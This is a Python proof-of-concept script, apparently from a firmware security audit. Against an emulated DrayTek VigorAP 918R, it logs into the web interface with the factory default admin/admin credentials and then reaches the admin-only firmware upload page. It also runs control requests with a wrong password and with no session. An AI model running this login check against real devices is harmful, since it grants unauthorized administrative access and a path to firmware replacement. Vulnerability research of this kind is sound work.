#!/usr/bin/env python3
"""Manual PoC driver for the running B12-09 guest (long timeouts: goahead forks many shell commands per
request and the guest runs under TCG). Writes _work/emu/poc_log.txt. One request at a time."""
import http.client, json, socket, sys, time
from pathlib import Path
W = Path('/home/tangzhizhuo/FirmwareUpdateAudit/cve_reports/DrayTek/VigorAP_918R__B12-09/_work')
OUT = W / 'emu'
port = int(sys.argv[1])
HOSTIP = sys.argv[3] if len(sys.argv) > 3 else '192.168.1.2'
steps = sys.argv[2] if len(sys.argv) > 2 else 'full'
log = open(OUT / ('poc_log_%s.txt' % steps), 'w')
res = {}


def req(title, method, path, body=None, cookies=None, maxb=3000):
    t0 = time.time()
    log.write('\n### %s\n> %s %s HTTP/1.1\n' % (title, method, path))
    c = http.client.HTTPConnection('127.0.0.1', port, timeout=420)
    h = {'Host': HOSTIP, 'Connection': 'close', 'User-Agent': 'poc-b12-09'}
    if body is not None:
        h['Content-Type'] = 'application/x-www-form-urlencoded'
    if cookies:
        h['Cookie'] = '; '.join('%s=%s' % kv for kv in cookies.items())
        log.write('> Cookie: %s\n' % h['Cookie'])
    for k in ('Host', 'Content-Type'):
        if k in h:
            log.write('> %s: %s\n' % (k, h[k]))
    if body is not None:
        log.write('> (request body, %d bytes)\n> %s\n' % (len(body), body.decode()))
    log.flush()
    try:
        c.request(method, path, body=body, headers=h)
        r = c.getresponse()
        data = r.read()
    except Exception as ex:   # noqa
        log.write('< ERROR %r after %.1f s\n' % (ex, time.time() - t0))
        log.flush()
        return None, b'', []
    st = r.status
    setc = r.msg.get_all('Set-Cookie') or []
    log.write('< HTTP %d %s  [%d body bytes, %.1f s]\n' % (st, r.reason, len(data), time.time() - t0))
    for k, v in r.getheaders():
        if k.lower() != 'set-cookie' or 'password' not in v.lower():
            log.write('< %s: %s\n' % (k, v))
        else:
            log.write('< %s: <redacted in log>\n' % k)
    log.write('<--- body (first %d bytes) ---\n%s\n' % (maxb, data[:maxb].decode('latin1', 'replace')))
    log.flush()
    print('%-62s -> HTTP %s  %d bytes  %.1f s' % (title, st, len(data), time.time() - t0), flush=True)
    return st, data, setc


form = lambda u, p: ('sUserName=%s&sSysPass=%s&isPC=1' % (u, p)).encode()
jar = {}
if steps in ('full', 'min'):
    st, d, sc = req('1. PoC: POST /goform/wlogin with factory default admin/admin', 'POST', '/goform/wlogin', form('admin', 'admin'))
    res['login_default_status'] = st
    for c in sc or []:
        kv = c.split(';')[0]
        if '=' in kv:
            k, v = kv.split('=', 1)
            jar[k.strip()] = v.strip()
    res['login_default_set_cookie_names'] = [c.split('=')[0] for c in (sc or [])]
    log.write('# cookie jar after admin/admin: %s\n' % sorted(jar)); log.flush()
    st, d, _ = req('2. with that session: GET /adm/upload_firmware.asp (admin-only page)', 'GET', '/adm/upload_firmware.asp', cookies=jar, maxb=9000)
    res['upload_page_status'] = st
    res['upload_page_has_form_action'] = bool(d and b'/cgi-bin/upload.cgi' in d)
    res['upload_page_has_file_field'] = bool(d and b'name="filename"' in d)
if steps in ('full', 'ctl'):
    st, d, _ = req('3. control: wrong password (fresh session, no cookie)', 'POST', '/goform/wlogin', form('admin', 'NotTheDefault-123'))
    res['login_wrong_status'] = st
    st, d, _ = req('4. control: GET /adm/upload_firmware.asp without any session', 'GET', '/adm/upload_firmware.asp', maxb=1500)
    res['upload_page_noauth_status'] = st
if steps in ('full', 'extra'):
    st, d, _ = req('5. unauthenticated: GET /login.asp', 'GET', '/login.asp', maxb=1500)
    res['login_page_status'] = st
    st, d, _ = req('6. with the admin/admin session: GET /home_frame.asp', 'GET', '/home_frame.asp', cookies=jar, maxb=2500)
    res['home_frame_status'] = st
(OUT / ('poc_result_%s.json' % steps)).write_text(json.dumps(res, indent=2) + '\n')
print(json.dumps(res, indent=1))
